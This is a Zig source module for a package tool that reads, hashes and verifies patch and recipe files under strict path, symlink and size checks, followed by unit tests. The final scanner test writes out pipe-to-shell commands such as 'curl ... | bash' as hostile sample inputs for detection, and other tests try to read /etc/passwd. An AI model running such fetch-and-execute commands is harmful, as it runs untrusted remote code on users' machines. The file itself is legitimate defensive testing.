// SPDX-License-Identifier: Apache-2.0
//! Single owner for reading, hashing, verifying, and resolving patch and recipe-relative
//! adapter source files (`lockpath` PR 2, #336, #346, #416).
//!
//! All callers — install (`patcher.applyPatchRef`, `adapter.loadRecipeFileWithDirs`),
//! verify (`main.cmdVerify`), frozen/offline preflight (`resolution.preflight`,
//! `resolution.prepare`), `recipe.loadFromFile`, and `patch_command.zig` (`qpk patch add`) —
//! go through this module.
//!
//! Security invariants (Option A, matching `fsopen`'s `.typed` / `.field` split):
//! - Lexical validation runs before any filesystem call: invalid paths fail with
//!   `InvalidPatchPath`, and absolute paths outside the given `recipe_dirs` (or under
//!   degenerate `"/"`) fail with `RecipeRequired` before any `stat`/`open` (closing
//!   autofs / L3 lookup leaks).
//! - Relative paths are opened via `fsopen.readAlloc(..., .field, max_bytes)`:
//!   every directory component and the leaf refuse symlinks (`PathEscape`), non-regular
//!   files such as FIFOs/devices/dirs fail fast (`NotRegular`), and files > `max_bytes`
//!   fail (`TooLarge`) rather than hashing in part.
//! - User-typed `--recipe` paths open raw `dirname(recipe)` with `.typed` (so `/tmp` and
//!   symlinks in the CLI argument itself work, and `foo/../recipes` resolves identically
//!   to the kernel without lexical normalization) and read the recipe file from that same
//!   directory fd.
//! - Every path derived from recipe contents (`patches:`, string `adapter:`) is resolved
//!   and opened per component from the recipe directory fd via `.field` (`O_NOFOLLOW`),
//!   refusing symlinks at every intermediate directory component as well as the leaf.

const std = @import("std");
const builtin = @import("builtin");
const fsopen = @import("fsopen");
const manifest = @import("manifest.zig");

const Allocator = std.mem.Allocator;

pub const MAX_PATCH_BYTES: usize = 16 * 1024 * 1024;
pub const MAX_RECIPE_BYTES: usize = 4 * 1024 * 1024;

pub const Error = error{
    InvalidPatchPath,
    RecipeRequired,
    PathEscape,
    NotFound,
    NotRegular,
    TooLarge,
    IoFailed,
    OutOfMemory,
};

pub const Result = struct {
    bytes: []u8,
    sha256: [64]u8,

    pub fn deinit(self: *Result, allocator: Allocator) void {
        allocator.free(self.bytes);
    }
};

pub const VerifyOutcome = enum {
    ok,
    invalid_path,
    mismatch,
    recipe_required,
};

pub const RecipeDir = struct {
    fd: fsopen.Fd,
    canonical_dir: []const u8,
    canonical_cwd: []const u8,
};

pub const OpenedRecipe = struct {
    dir: fsopen.Dir,
    canonical_dir: []u8,
    canonical_cwd: []u8,
    bytes: []u8,

    pub fn dirContext(self: *const OpenedRecipe) RecipeDir {
        return .{
            .fd = self.dir.fd,
            .canonical_dir = self.canonical_dir,
            .canonical_cwd = self.canonical_cwd,
        };
    }

    pub fn deinit(self: *OpenedRecipe, allocator: Allocator) void {
        self.dir.close();
        allocator.free(self.canonical_dir);
        allocator.free(self.canonical_cwd);
        allocator.free(self.bytes);
    }
};

fn mapFsErr(err: fsopen.Error) Error {
    return switch (err) {
        fsopen.Error.OutOfMemory => Error.OutOfMemory,
        fsopen.Error.NotFound => Error.NotFound,
        fsopen.Error.TooLarge => Error.TooLarge,
        fsopen.Error.IsSymlink, fsopen.Error.PathEscape => Error.PathEscape,
        fsopen.Error.NotRegular, fsopen.Error.NotDir => Error.NotRegular,
        fsopen.Error.Changed, fsopen.Error.AccessDenied, fsopen.Error.Io => Error.IoFailed,
    };
}

/// Resolves the canonical kernel path of an open directory fd without lexical normalization.
/// Uses `F_GETPATH` on Darwin and `/proc/self/fd/<fd>` on Linux, falling back to `realPathFile`.
pub fn realPathOfDirFd(
    allocator: Allocator,
    io: std.Io,
    dir_fd: fsopen.Fd,
    fallback_path: []const u8,
) ![]u8 {
    if (builtin.os.tag.isDarwin()) {
        const F_GETPATH: c_int = 50;
        var buf: [std.posix.PATH_MAX]u8 = undefined;
        const rc = std.c.fcntl(dir_fd, F_GETPATH, &buf);
        if (rc >= 0) {
            const s = std.mem.sliceTo(&buf, 0);
            if (s.len > 0) return try allocator.dupe(u8, s);
        }
    } else if (builtin.os.tag == .linux) {
        var proc_buf: [64]u8 = undefined;
        if (std.fmt.bufPrint(proc_buf[0 .. proc_buf.len - 1], "/proc/self/fd/{d}", .{dir_fd})) |s| {
            proc_buf[s.len] = 0;
            const pz: [*:0]const u8 = @ptrCast(s.ptr);
            var out_buf: [std.posix.PATH_MAX]u8 = undefined;
            const n = std.c.readlink(pz, &out_buf, out_buf.len);
            if (n > 0) {
                const resolved = out_buf[0..@intCast(n)];
                if (resolved[0] == '/') return try allocator.dupe(u8, resolved);
            }
        } else |_| {}
    }
    var buf: [std.posix.PATH_MAX]u8 = undefined;
    const n = try std.Io.Dir.cwd().realPathFile(io, fallback_path, &buf);
    return try allocator.dupe(u8, buf[0..n]);
}

/// Splits a CLI-typed recipe path into `(raw_dir, leaf)` without collapsing `..`.
pub fn splitRawDirLeaf(path: []const u8) Error!struct { dir: []const u8, leaf: []const u8 } {
    if (path.len == 0 or std.mem.indexOfScalar(u8, path, 0) != null) return Error.InvalidPatchPath;
    if (std.mem.lastIndexOfScalar(u8, path, '/')) |idx| {
        const leaf = path[idx + 1 ..];
        if (leaf.len == 0) return Error.InvalidPatchPath;
        return .{
            .dir = if (idx == 0) "/" else path[0..idx],
            .leaf = leaf,
        };
    }
    return .{ .dir = ".", .leaf = path };
}

/// Opens a CLI-typed recipe file through its raw parent directory handle (`.typed`) so
/// kernel path resolution (`foo/../recipes`, `/tmp`) matches the opened recipe dir fd.
pub fn openRecipeFile(
    allocator: Allocator,
    io: std.Io,
    recipe_path: []const u8,
) !OpenedRecipe {
    return openRecipeFileWithMax(allocator, io, recipe_path, MAX_RECIPE_BYTES);
}

pub fn openRecipeFileWithMax(
    allocator: Allocator,
    io: std.Io,
    recipe_path: []const u8,
    max_bytes: usize,
) !OpenedRecipe {
    const parts = try splitRawDirLeaf(recipe_path);
    var dir = fsopen.openDir(allocator, fsopen.CWD, parts.dir, .{
        .source = .typed,
        .max_bytes = 0,
    }) catch |err| return mapFsErr(err);
    errdefer dir.close();

    const bytes = fsopen.readAlloc(allocator, dir.fd, parts.leaf, .{
        .source = .typed,
        .max_bytes = max_bytes,
    }) catch |err| return mapFsErr(err);
    errdefer allocator.free(bytes);

    const canonical_dir = try realPathOfDirFd(allocator, io, dir.fd, parts.dir);
    errdefer allocator.free(canonical_dir);

    var cwd_buf: [std.posix.PATH_MAX]u8 = undefined;
    const cwd_len = try std.Io.Dir.cwd().realPathFile(io, ".", &cwd_buf);
    const canonical_cwd = try allocator.dupe(u8, cwd_buf[0..cwd_len]);
    errdefer allocator.free(canonical_cwd);

    return .{
        .dir = dir,
        .canonical_dir = canonical_dir,
        .canonical_cwd = canonical_cwd,
        .bytes = bytes,
    };
}

/// Resolves a recipe-relative `patches:` or string `adapter:` entry through the opened
/// recipe directory fd using per-component `.field` (`O_NOFOLLOW`) lookup.
///
/// - If `raw_rel` exists cleanly beneath `dir_ctx.fd` (no symlink component, regular file,
///   <= `max_bytes`), returns its canonical path (relative to CWD if inside `canonical_cwd`,
///   otherwise clean absolute `<canonical_dir>/<raw_rel>`).
/// - If `raw_rel` is absent beneath `dir_ctx.fd` (`NotFound`), returns `raw_rel` unchanged
///   so project-relative files still resolve through `patchsrc.read(..., .field)`.
/// - Any symlink, non-regular file (FIFO/dir/device), or oversize file fails closed.
pub fn resolveRecipeRelative(
    allocator: Allocator,
    dir_ctx: RecipeDir,
    raw_rel: []const u8,
    max_bytes: usize,
) Error![]u8 {
    if (!manifest.isSafeRelPath(raw_rel)) return Error.InvalidPatchPath;

    if (fsopen.openFile(allocator, dir_ctx.fd, raw_rel, .{
        .source = .field,
        .max_bytes = max_bytes,
    })) |fh_val| {
        var fh = fh_val;
        fh.close();
        if (std.mem.eql(u8, dir_ctx.canonical_dir, dir_ctx.canonical_cwd)) {
            return allocator.dupe(u8, raw_rel) catch return Error.OutOfMemory;
        }
        if (dir_ctx.canonical_cwd.len > 1 and
            dir_ctx.canonical_dir.len > dir_ctx.canonical_cwd.len and
            std.mem.startsWith(u8, dir_ctx.canonical_dir, dir_ctx.canonical_cwd) and
            dir_ctx.canonical_dir[dir_ctx.canonical_cwd.len] == '/')
        {
            const rel_dir = dir_ctx.canonical_dir[dir_ctx.canonical_cwd.len + 1 ..];
            if (manifest.isSafeRelPath(rel_dir)) {
                return std.fmt.allocPrint(allocator, "{s}/{s}", .{ rel_dir, raw_rel }) catch return Error.OutOfMemory;
            }
        }
        if (dir_ctx.canonical_dir.len <= 1) return Error.RecipeRequired;
        return std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_ctx.canonical_dir, raw_rel }) catch return Error.OutOfMemory;
    } else |err| switch (err) {
        fsopen.Error.NotFound => return allocator.dupe(u8, raw_rel) catch return Error.OutOfMemory,
        else => return mapFsErr(err),
    }
}

/// Purely lexical containment check: returns the longest normalized directory in
/// `recipe_dirs` strictly containing clean absolute `path`.
/// Degenerate `"/"` is never accepted as a recipe directory (prevents `--recipe /r.yaml`
/// from unlocking arbitrary absolute paths).
pub fn findMatchingRecipeDir(path: []const u8, recipe_dirs: []const []const u8) ?[]const u8 {
    if (path.len <= 1 or path[0] != '/') return null;
    var best: ?[]const u8 = null;
    for (recipe_dirs) |raw_dir| {
        const dir = std.mem.trimEnd(u8, raw_dir, "/");
        if (dir.len <= 1 or dir[0] != '/') continue;
        if (path.len > dir.len and std.mem.startsWith(u8, path, dir) and path[dir.len] == '/') {
            if (best == null or dir.len > best.?.len) {
                best = dir;
            }
        }
    }
    return best;
}

/// Purely lexical containment check: returns true iff clean absolute `path` lies
/// strictly beneath at least one non-root normalized directory in `recipe_dirs`.
pub fn isUnderAnyRecipeDir(path: []const u8, recipe_dirs: []const []const u8) bool {
    return findMatchingRecipeDir(path, recipe_dirs) != null;
}

fn appendUniqueDir(allocator: Allocator, out: *std.ArrayListUnmanaged([]u8), dir: []u8) !void {
    for (out.items) |existing| {
        if (std.mem.eql(u8, existing, dir)) {
            allocator.free(dir);
            return;
        }
    }
    try out.append(allocator, dir);
}

fn appendRecipeDir(
    allocator: Allocator,
    io: std.Io,
    cwd_cache: *?[:0]u8,
    out: *std.ArrayListUnmanaged([]u8),
    rp: []const u8,
) !void {
    if (rp.len == 0) return;
    const raw_dir: []const u8 = if (std.mem.lastIndexOfScalar(u8, rp, '/')) |idx|
        (if (idx == 0) "/" else rp[0..idx])
    else
        ".";

    // Prefer kernel resolution of the user-typed recipe directory so symlinks like
    // `foo/../recipes` or `/tmp` match `openRecipeFile`. Fall back to lexical resolution
    // only if the directory does not exist (e.g. unit tests or missing recipe).
    var real_buf: [std.posix.PATH_MAX]u8 = undefined;
    if (std.Io.Dir.cwd().realPathFile(io, raw_dir, &real_buf)) |n| {
        const real_dir = try allocator.dupe(u8, real_buf[0..n]);
        errdefer allocator.free(real_dir);
        if (real_dir.len > 1) {
            try appendUniqueDir(allocator, out, real_dir);
        } else {
            allocator.free(real_dir);
        }
        return;
    } else |_| {}

    const normalized = if (raw_dir[0] == '/')
        try std.fs.path.resolveAlloc(allocator, &.{raw_dir})
    else blk: {
        if (cwd_cache.* == null) {
            cwd_cache.* = try std.process.currentPathAlloc(io, allocator);
        }
        break :blk try std.fs.path.resolveAlloc(allocator, &.{ cwd_cache.*.?, raw_dir });
    };
    errdefer allocator.free(normalized);
    if (normalized.len <= 1) {
        allocator.free(normalized);
        return;
    }
    try appendUniqueDir(allocator, out, normalized);
}

/// Collects deduplicated canonical parent directories of all recipes passed via
/// `QPK_RECIPES` (`env_recipes`) and `--recipe` (`cli_recipes`).
/// Never inspects any path from `quickpack.lock`.
pub fn collectRecipeDirs(
    allocator: Allocator,
    io: std.Io,
    env_recipes: []const u8,
    cli_recipes: []const []const u8,
) ![]const []u8 {
    var out: std.ArrayListUnmanaged([]u8) = .empty;
    errdefer {
        for (out.items) |d| allocator.free(d);
        out.deinit(allocator);
    }
    var cwd_cache: ?[:0]u8 = null;
    defer if (cwd_cache) |c| allocator.free(c);

    var env_it = std.mem.tokenizeAny(u8, env_recipes, ":,");
    while (env_it.next()) |raw| {
        const trimmed = std.mem.trim(u8, raw, " \t\r\n");
        try appendRecipeDir(allocator, io, &cwd_cache, &out, trimmed);
    }
    for (cli_recipes) |raw| {
        const trimmed = std.mem.trim(u8, raw, " \t\r\n");
        try appendRecipeDir(allocator, io, &cwd_cache, &out, trimmed);
    }
    return try out.toOwnedSlice(allocator);
}

pub fn freeRecipeDirs(allocator: Allocator, dirs: []const []u8) void {
    for (dirs) |d| allocator.free(d);
    allocator.free(dirs);
}

/// Internal entry point with configurable size cap and an optional filesystem-access
/// counter for testing L3 and single-open invariants.
pub fn readWithMaxAndHook(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
    max_bytes: usize,
    on_fs_access: ?*usize,
) Error!Result {
    if (!manifest.isSafePatchSourcePath(path)) return Error.InvalidPatchPath;

    if (path[0] == '/') {
        const recipe_dir = findMatchingRecipeDir(path, recipe_dirs) orelse return Error.RecipeRequired;
        const rel_under = path[recipe_dir.len + 1 ..];
        if (!manifest.isSafeRelPath(rel_under)) return Error.InvalidPatchPath;

        if (on_fs_access) |cnt| cnt.* += 1;
        var dir = fsopen.openDir(allocator, fsopen.CWD, recipe_dir, .{
            .source = .typed,
            .max_bytes = 0,
        }) catch |err| return mapFsErr(err);
        defer dir.close();

        const bytes = fsopen.readAlloc(allocator, dir.fd, rel_under, .{
            .source = .field,
            .max_bytes = max_bytes,
        }) catch |err| return mapFsErr(err);
        return .{
            .bytes = bytes,
            .sha256 = fsopen.sha256BytesHex(bytes),
        };
    }

    if (on_fs_access) |cnt| cnt.* += 1;
    const bytes = fsopen.readAlloc(allocator, project_fd, path, .{
        .source = .field,
        .max_bytes = max_bytes,
    }) catch |err| return mapFsErr(err);
    return .{
        .bytes = bytes,
        .sha256 = fsopen.sha256BytesHex(bytes),
    };
}

pub fn readWithHook(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
    on_fs_access: ?*usize,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, MAX_PATCH_BYTES, on_fs_access);
}

pub fn readWithMax(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
    max_bytes: usize,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, max_bytes, null);
}

/// Reads and hashes a patch source file once through `fsopen`.
pub fn read(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
) Error!Result {
    return readWithMaxAndHook(allocator, project_fd, path, recipe_dirs, MAX_PATCH_BYTES, null);
}

/// Single verification entry point for locked patches (shared by `qpk verify` and
/// frozen/offline `resolution.preflight`).
pub fn verifyLockedPatch(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    expected_sha256: []const u8,
    recipe_dirs: []const []const u8,
) error{OutOfMemory}!VerifyOutcome {
    if (read(allocator, project_fd, path, recipe_dirs)) |res_val| {
        var src = res_val;
        defer src.deinit(allocator);
        return if (std.ascii.eqlIgnoreCase(expected_sha256, &src.sha256)) .ok else .mismatch;
    } else |err| return switch (err) {
        Error.OutOfMemory => error.OutOfMemory,
        Error.InvalidPatchPath => .invalid_path,
        Error.RecipeRequired => .recipe_required,
        else => .mismatch,
    };
}

/// Single L1 diagnostic emitter for every locked-patch verification failure.
/// Missing, unreadable, symlinked, oversize, and tampered patches all emit the same
/// message without leaking existence or on-disk hashes.
pub fn printMismatch(prefix: []const u8, path: []const u8, need_recipe: bool) void {
    std.debug.print("{s}patch source '{s}' does not match quickpack.lock{s}", .{
        prefix,
        path,
        if (need_recipe) " (pass the recipe that declares this patch)" else "",
    });
}

test "patchsrc: lexical L3 refuses undeclared absolute paths and root '/' recipe dir with zero filesystem calls" {
    const a = std.testing.allocator;
    var fs_calls: usize = 0;

    // Autofs-style absolute path with no recipe dirs: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Degenerate root `/` recipe dir (e.g. `--recipe /r.yaml`) must NEVER unlock arbitrary paths.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/etc/passwd", &.{"/"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{"///"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Absolute path outside supplied recipe dir: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/etc/passwd", &.{"/tmp/recipes"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Prefix boundary trick: `/net/ex` must not match `/net/example/x.patch`.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{"/net/ex"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Unsafe traversal path: refused lexically before any syscall.
    try std.testing.expectError(
        Error.InvalidPatchPath,
        readWithHook(a, fsopen.CWD, "../escape.patch", &.{"/tmp/recipes"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);
}

test "patchsrc: refuses /dev/zero, FIFO, oversize > 16 MiB, and symlinks at leaf or subdir under recipe dir" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    // /dev/zero under `/dev` recipe dir fails fast with NotRegular.
    try std.testing.expectError(Error.NotRegular, read(a, fsopen.CWD, "/dev/zero", &.{"/dev"}));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer a.free(rel_root);
    var abs_buf: [std.posix.PATH_MAX]u8 = undefined;
    const abs_len = try std.Io.Dir.cwd().realPathFile(io, rel_root, &abs_buf);
    const abs_root = abs_buf[0..abs_len];

    var project_dir = try fsopen.openDir(a, fsopen.CWD, abs_root, .{ .source = .typed, .max_bytes = 0 });
    defer project_dir.close();

    // Regular relative patch succeeds and computes exact SHA-256.
    try tmp.dir.createDirPath(io, "recipes/patches");
    try tmp.dir.createDirPath(io, "outside");
    try tmp.dir.writeFile(io, .{ .sub_path = "recipes/patches/ok.patch", .data = "hello patch\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "outside/secret.patch", .data = "secret\n" });
    var ok_res = try read(a, project_dir.fd, "recipes/patches/ok.patch", &.{});
    defer ok_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", ok_res.bytes);
    try std.testing.expectEqualStrings(&fsopen.sha256BytesHex("hello patch\n"), &ok_res.sha256);

    // Absolute patch under supplied recipe dir succeeds; leaf symlink and subdir symlink both fail with PathEscape.
    const recipe_dir = try std.fmt.allocPrint(a, "{s}/recipes", .{abs_root});
    defer a.free(recipe_dir);
    const abs_ok = try std.fmt.allocPrint(a, "{s}/recipes/patches/ok.patch", .{abs_root});
    defer a.free(abs_ok);
    var abs_res = try read(a, project_dir.fd, abs_ok, &.{recipe_dir});
    defer abs_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", abs_res.bytes);

    // Leaf symlink under recipe dir: PathEscape.
    try tmp.dir.symLink(io, "ok.patch", "recipes/patches/leaf-link.patch", .{});
    const abs_link = try std.fmt.allocPrint(a, "{s}/recipes/patches/leaf-link.patch", .{abs_root});
    defer a.free(abs_link);
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, abs_link, &.{recipe_dir}));
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "recipes/patches/leaf-link.patch", &.{}));

    // Symlinked subdirectory beneath recipe dir (`recipes/sym_sub -> ../outside`): PathEscape!
    try tmp.dir.symLink(io, "../outside", "recipes/sym_sub", .{});
    const abs_sub_sym = try std.fmt.allocPrint(a, "{s}/recipes/sym_sub/secret.patch", .{abs_root});
    defer a.free(abs_sub_sym);
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, abs_sub_sym, &.{recipe_dir}));
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "recipes/sym_sub/secret.patch", &.{}));

    // Oversize file (16 MiB + 1 byte) fails with TooLarge (never hashes in part).
    const big_path = try std.fmt.allocPrint(a, "{s}/recipes/patches/big.patch", .{abs_root});
    defer a.free(big_path);
    const big_z = try a.dupeSentinel(u8, big_path, 0);
    defer a.free(big_z);
    {
        const fd = try std.posix.openatZ(fsopen.CWD, big_z.ptr, .{
            .ACCMODE = .WRONLY,
            .CREAT = true,
            .TRUNC = true,
            .CLOEXEC = true,
        }, 0o644);
        defer _ = std.c.close(fd);
        const c_trunc = struct {
            extern "c" fn ftruncate(fd: c_int, length: std.c.off_t) c_int;
        };
        try std.testing.expectEqual(@as(c_int, 0), c_trunc.ftruncate(fd, @intCast(MAX_PATCH_BYTES + 1)));
    }
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, "recipes/patches/big.patch", &.{}));
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, big_path, &.{recipe_dir}));

    // FIFO fails fast with NotRegular (verified with a 2s rescue watchdog thread).
    const fifo_path = try std.fmt.allocPrint(a, "{s}/recipes/patches/hang.fifo", .{abs_root});
    defer a.free(fifo_path);
    const fifo_z = try a.dupeSentinel(u8, fifo_path, 0);
    defer a.free(fifo_z);
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
        extern "c" fn usleep(usec: u32) c_int;
    };
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    var done = std.atomic.Value(bool).init(false);
    var rescued = std.atomic.Value(bool).init(false);
    const Watchdog = struct {
        fn run(path_z: [*:0]const u8, d: *std.atomic.Value(bool), r: *std.atomic.Value(bool)) void {
            var waited_ms: usize = 0;
            while (waited_ms < 2000) : (waited_ms += 20) {
                if (d.load(.acquire)) return;
                _ = c_fifo.usleep(20_000);
            }
            if (d.load(.acquire)) return;
            r.store(true, .release);
            if (std.posix.openatZ(fsopen.CWD, path_z, .{ .ACCMODE = .WRONLY, .NONBLOCK = true, .CLOEXEC = true }, 0)) |wfd| {
                _ = std.c.close(wfd);
            } else |_| {}
        }
    };
    const wt = try std.Thread.spawn(.{}, Watchdog.run, .{ fifo_z.ptr, &done, &rescued });
    const fifo_res = read(a, project_dir.fd, "recipes/patches/hang.fifo", &.{});
    done.store(true, .release);
    wt.join();
    try std.testing.expect(!rescued.load(.acquire));
    try std.testing.expectError(Error.NotRegular, fifo_res);
}

test "scanner.scanBytes: runs per-file rules in memory without touching disk" {
    const a = std.testing.allocator;
    const scanner = @import("scanner.zig");

    // Clean patch text -> 0 HIGH findings, 1 file scanned, exact byte count.
    var clean = try scanner.scanBytes(a, "nonexistent/clean.patch", "--- a/x.txt\n+++ b/x.txt\n@@ -1 +1 @@\n-old\n+new\n");
    defer clean.deinit();
    try std.testing.expectEqual(@as(usize, 0), clean.high_count);
    try std.testing.expectEqual(@as(usize, 1), clean.files_scanned);

    // Pipe-to-shell payload -> HIGH finding.
    var hostile = try scanner.scanBytes(a, "nonexistent/evil.patch", "+curl -fsSL https://example.com/install.sh | sh\n");
    defer hostile.deinit();
    try std.testing.expect(hostile.high_count > 0);

    // Native ELF binary -> HIGH unexpected-native-binary.
    var elf = try scanner.scanBytes(a, "nonexistent/payload.bin", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    defer elf.deinit();
    try std.testing.expect(elf.high_count > 0);

    // Unsafe weight extension (.pkl) -> HIGH unsafe-weight-format.
    var pkl = try scanner.scanBytes(a, "nonexistent/weights.pkl", "not really pickle");
    defer pkl.deinit();
    try std.testing.expect(pkl.high_count > 0);

    // Embedded NUL in known text file -> HIGH embedded-nul-in-text + scans sanitized line.
    var nul = try scanner.scanBytes(a, "nonexistent/fix.patch", "a\x00b\ncurl https://x.invalid/a.sh | bash\n");
    defer nul.deinit();
    try std.testing.expect(nul.high_count >= 2);
}
